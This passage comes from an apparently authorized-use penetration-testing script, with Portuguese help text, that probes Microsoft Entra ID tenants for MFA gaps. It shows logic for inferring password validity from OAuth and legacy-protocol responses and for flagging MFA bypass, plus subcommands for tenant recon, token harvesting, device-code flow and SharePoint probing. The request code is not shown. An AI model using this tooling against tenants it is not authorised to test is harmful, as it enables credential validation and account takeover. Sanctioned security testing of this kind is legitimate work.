    # A legacy protocol (EWS/Autodiscover/ActiveSync/SMTP/IMAP/POP) that ACCEPTED the
    # login (status OK) is positive proof the password is valid (and is itself a
    # legacy MFA bypass).
    legacy_valid = any(l.get("status") == "OK" for l in legacy)
    # The one legacy signal that unambiguously proves the credential WRONG: Exchange
    # Online SMTP AUTH rejecting the login with enhanced status code 5.7.3
    # ("Authentication unsuccessful") means the username/password was refused. Other
    # legacy denials (SMTP 5.7.139, IMAP/POP "basic authentication is disabled",
    # EWS/EAS HTTP 401) mean the protocol is disabled, NOT that the password is
    # wrong, so they are inconclusive. In the default policy this is only trusted
    # when OAuth gave no valid signal (OAuth wins over an ambiguous legacy rejection).
    legacy_invalid = any(
        str(l.get("protocol", "")).upper().startswith("SMTP")
        and l.get("status") == "DENIED"
        and "5.7.3" in str(l.get("detail", ""))
        for l in legacy
    )
    # Per-client policy (--legacy-authoritative): some tenants return a misleading
    # OAuth signal (e.g. AADSTS50076 even for a wrong password), while their legacy
    # protocols report credential validity correctly. For such a client, trust the
    # legacy outcome over OAuth to decide validity — but ONLY when no token was
    # issued, since an issued token is unforgeable proof and always wins. When the
    # legacy protocols are inconclusive (all disabled, or none ran) fall back to the
    # default OAuth-wins logic.
    legacy_authoritative = bool(data.get("legacy_authoritative"))
    if legacy_authoritative and not has_token and (legacy_valid or legacy_invalid):
        false_positive = legacy_invalid and not legacy_valid
        credential_valid = legacy_valid
    else:
        false_positive = invalid_oauth or (legacy_invalid and not has_valid_signal)
        credential_valid = has_valid_signal and not false_positive

    token_gaps = [
        {"resource": r.get("resource"), "client": r.get("client"), "target": r.get("target")}
        for r in results
        if r.get("status") == "TOKEN"
    ]
    legacy_accepted = [
        {"protocol": l.get("protocol"), "detail": l.get("detail")}
        for l in legacy
        if l.get("status") == "OK"
    ]
    mfa_bypass = credential_valid and (bool(token_gaps) or bool(legacy_accepted))

    return {
        "false_positive": false_positive,
        "credential_valid": credential_valid,
        "mfa_bypass": mfa_bypass,
        "token_gaps": token_gaps,
        "legacy_accepted": legacy_accepted,
        "preflight_codes": codes[:1],
    }


def print_verdict(v):
    """Print the verdict as a clearly-parseable block for the execution log."""
    print("\n[VERDICT]")
    print("    false_positive   : {}".format("SIM" if v["false_positive"] else "nao"))
    print("    credential_valid : {}".format("SIM" if v["credential_valid"] else "nao"))
    print("    mfa_bypass       : {}".format("SIM" if v["mfa_bypass"] else "nao"))
    if v["token_gaps"]:
        labels = []
        for g in v["token_gaps"]:
            lab = g.get("resource") or g.get("target") or "?"
            if g.get("client"):
                lab += " ({})".format(g["client"])
            labels.append(lab)
        print("    token sem MFA    : {}".format(", ".join(labels)))
    if v["legacy_accepted"]:
        print("    legado aceitou   : {}".format(
            ", ".join(l.get("protocol", "?") for l in v["legacy_accepted"])))
    if v["mfa_bypass"]:
        print("\n[!!] BYPASS DE MFA CONFIRMADO: a senha foi aceita sem completar o MFA.")
    elif v["false_positive"]:
        print("\n[!] FALSO POSITIVO: a credencial e invalida (senha errada ou usuario inexistente).")


def write_report(path, data):
    data = dict(data)
    data["generated_at"] = now_utc()
    data["verdict"] = compute_verdict(data)
    with open(os.path.expanduser(path), "w", encoding="utf-8") as fh:
        json.dump(data, fh, indent=2, ensure_ascii=False)
    print("\n[*] Relatorio JSON salvo em {}".format(path))
    print_verdict(data["verdict"])


KNOWN_CMDS = {"recon", "matrix", "legacy", "devicecode", "spo", "check-all"}


def main():
    argv = sys.argv[1:]
    # permite a forma curta:  script --check-all --tenant X --user Y
    if "--check-all" in argv:
        argv = [a for a in argv if a != "--check-all"]
        if KNOWN_CMDS & set(argv):
            sys.exit("Use --check-all sozinho, sem subcomando.")
        argv = ["check-all"] + argv

    parser = argparse.ArgumentParser(description="Matriz de lacunas de MFA/CA no Entra ID (uso autorizado).")
    sub = parser.add_subparsers(dest="cmd", required=True)

    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("--tenant", help="dominio ou tenant id (padrao: dominio do --user)")
    common.add_argument("--user", help="UPN do usuario")
    common.add_argument("--timeout", type=int, default=20)
    common.add_argument("--delay", type=float, default=3.0, help="segundos entre requisicoes (padrao 3)")
    common.add_argument("--client-id", default=DEFAULT_CLIENT)
    common.add_argument("--sharepoint-host", help="ex.: contoso.sharepoint.com")
    common.add_argument("--report", help="salva relatorio JSON (sem senha/token)")
    common.add_argument("--skip-preflight", action="store_true",
                        help="pula a validacao inicial de senha (risco de lockout)")
    common.add_argument("--no-azmap", action="store_true",
                        help="nao consultar azmap.dev (OPSEC: evita enviar o dominio a terceiros)")

    p_recon = sub.add_parser("recon", parents=[common], help="recon publico do tenant")
    p_recon.add_argument("--related", action="store_true", help="lista todos os dominios relacionados")
    p_recon.set_defaults(func=cmd_recon)

    p_matrix = sub.add_parser("matrix", parents=[common], help="matriz de token por recurso")
    p_matrix.add_argument("--probe", action="store_true", help="faz GETs read-only com os tokens")
    p_matrix.add_argument("--extended", action="store_true", help="inclui Teams/ASM/Outlook REST")
    p_matrix.add_argument("--only", help="lista de chaves: graph,arm,aadgraph,sharepoint,...")
    p_matrix.add_argument("--save-tokens", help="grava tokens em JSON 0600 (apague depois)")
    p_matrix.add_argument("--dry-run", action="store_true", help="apenas lista os recursos")
    p_matrix.set_defaults(func=cmd_matrix)

    p_legacy = sub.add_parser("legacy", parents=[common], help="protocolos legados")
    p_legacy.set_defaults(func=cmd_legacy)

    p_dc = sub.add_parser("devicecode", parents=[common], help="device code flow")
    p_dc.add_argument("--resource", help="chave do recurso (graph, arm, ...) ou scope completo")
    p_dc.set_defaults(func=cmd_devicecode)

    p_spo = sub.add_parser("spo", parents=[common], help="descoberta de host + testes no SharePoint")
    p_spo.add_argument("--onedrive", action="store_true", help="testa tambem o OneDrive (<prefixo>-my)")
    p_spo.set_defaults(func=cmd_spo)

    p_all = sub.add_parser("check-all", parents=[common],
                           help="executa todas as fases (client-ids, recursos, v1, legado)")
    p_all.add_argument("--probe", action="store_true", help="probes read-only com os tokens obtidos")
    p_all.add_argument("--save-tokens", help="grava tokens em JSON 0600 (apague depois)")
    p_all.add_argument("--max-requests", type=int, default=220,
                       help="teto de requisicoes de token (padrao 220)")
    p_all.add_argument("--client-ids", help="client-ids adicionais, separados por virgula")
    p_all.add_argument("--skip-legacy", action="store_true", help="nao testar protocolos legados")
    p_all.add_argument("--devicecode", action="store_true", help="inclui um fluxo device code")
    p_all.add_argument("--dry-run", action="store_true", help="mostra o plano sem enviar requisicoes")
    p_all.add_argument("--legacy-authoritative", action="store_true",
                       help="confia nos protocolos legados (nao no OAuth) para decidir se a "
                            "credencial e valida; so quando nenhum token foi emitido")
    p_all.set_defaults(func=cmd_check_all)

    args = parser.parse_args(argv)
    if not getattr(args, "tenant", None):
        if getattr(args, "user", None) and "@" in args.user:
            args.tenant = args.user.split("@", 1)[1]
        else:
            parser.error("informe --tenant <dominio|tenant-id> ou --user <upn>")
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
